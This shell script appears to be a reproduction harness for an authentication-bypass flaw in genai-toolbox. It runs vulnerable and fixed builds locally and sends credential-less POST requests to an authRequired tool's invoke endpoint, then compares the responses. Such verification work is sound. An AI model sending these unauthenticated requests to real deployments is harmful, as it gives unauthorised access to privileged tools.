#!/bin/sh
# In-container harness: start the vulnerable and fixed genai-toolbox binaries
# with an authRequired tool, then call it with no credentials.
set -u
cd "$(dirname "$0")"

fail() { echo "RESULT FAIL $*"; exit 1; }

# start_toolbox <name> <port> -> pid
start_toolbox() {
  "./toolbox-$1" \
      --config config.yaml \
      --address 127.0.0.1 \
      --port "$2" \
      --enable-api \
      --disable-version-check \
      --disable-reload \
      >"/tmp/$1.server.log" 2>&1 &
  echo $!
}

wait_ready() {
  i=0
  while [ "$i" -lt 150 ]; do
    if curl -fsS "http://127.0.0.1:$1/healthz" >/dev/null 2>&1; then
      return 0
    fi
    i=$((i + 1))
    sleep 0.1
  done
  return 1
}

# emit <kind> <build> <tool> <status> <body>
emit() {
  printf '%s %s %s %s %s\n' "$1" "$2" "$3" "$4" "$5"
}

probe() {
  build="$1"
  port="$2"

  # Tool manifest: shows authRequired is accepted and advertised.
  st=$(curl -sS -o /tmp/manifest.body -w '%{http_code}' \
       "http://127.0.0.1:${port}/api/tool/privileged_wait")
  emit MANIFEST "$build" privileged_wait "$st" "$(cat /tmp/manifest.body)"

  # No Authorization header, no <authservice>_token header: unauthenticated.
  st=$(curl -sS -o /tmp/priv.body -w '%{http_code}' -X POST \
       -H 'Content-Type: application/json' \
       -d '{"duration":"0s"}' \
       "http://127.0.0.1:${port}/api/tool/privileged_wait/invoke")
  emit INVOKE "$build" privileged_wait "$st" "$(cat /tmp/priv.body)"

  # Control tool without authRequired.
  st=$(curl -sS -o /tmp/pub.body -w '%{http_code}' -X POST \
       -H 'Content-Type: application/json' \
       -d '{"duration":"0s"}' \
       "http://127.0.0.1:${port}/api/tool/public_wait/invoke")
  emit INVOKE "$build" public_wait "$st" "$(cat /tmp/pub.body)"
}

echo "HARNESS genai-toolbox CVE-2026-115487 tool auth bypass"
echo "HARNESS vulnerable=v1.14.0 fixed=v1.14.0+00ce6356a5"

VPID=$(start_toolbox vuln 5001)
wait_ready 5001 || { cat /tmp/vuln.server.log; fail "vulnerable server did not become ready"; }
probe vuln 5001
kill "$VPID" 2>/dev/null
wait "$VPID" 2>/dev/null

FPID=$(start_toolbox fixed 5002)
wait_ready 5002 || { cat /tmp/fixed.server.log; fail "fixed server did not become ready"; }
probe fixed 5002
kill "$FPID" 2>/dev/null
wait "$FPID" 2>/dev/null

echo "LOG vuln.server.log"
sed 's/^/LOG /' /tmp/vuln.server.log
echo "LOG fixed.server.log"
sed 's/^/LOG /' /tmp/fixed.server.log

echo "RESULT PASS"
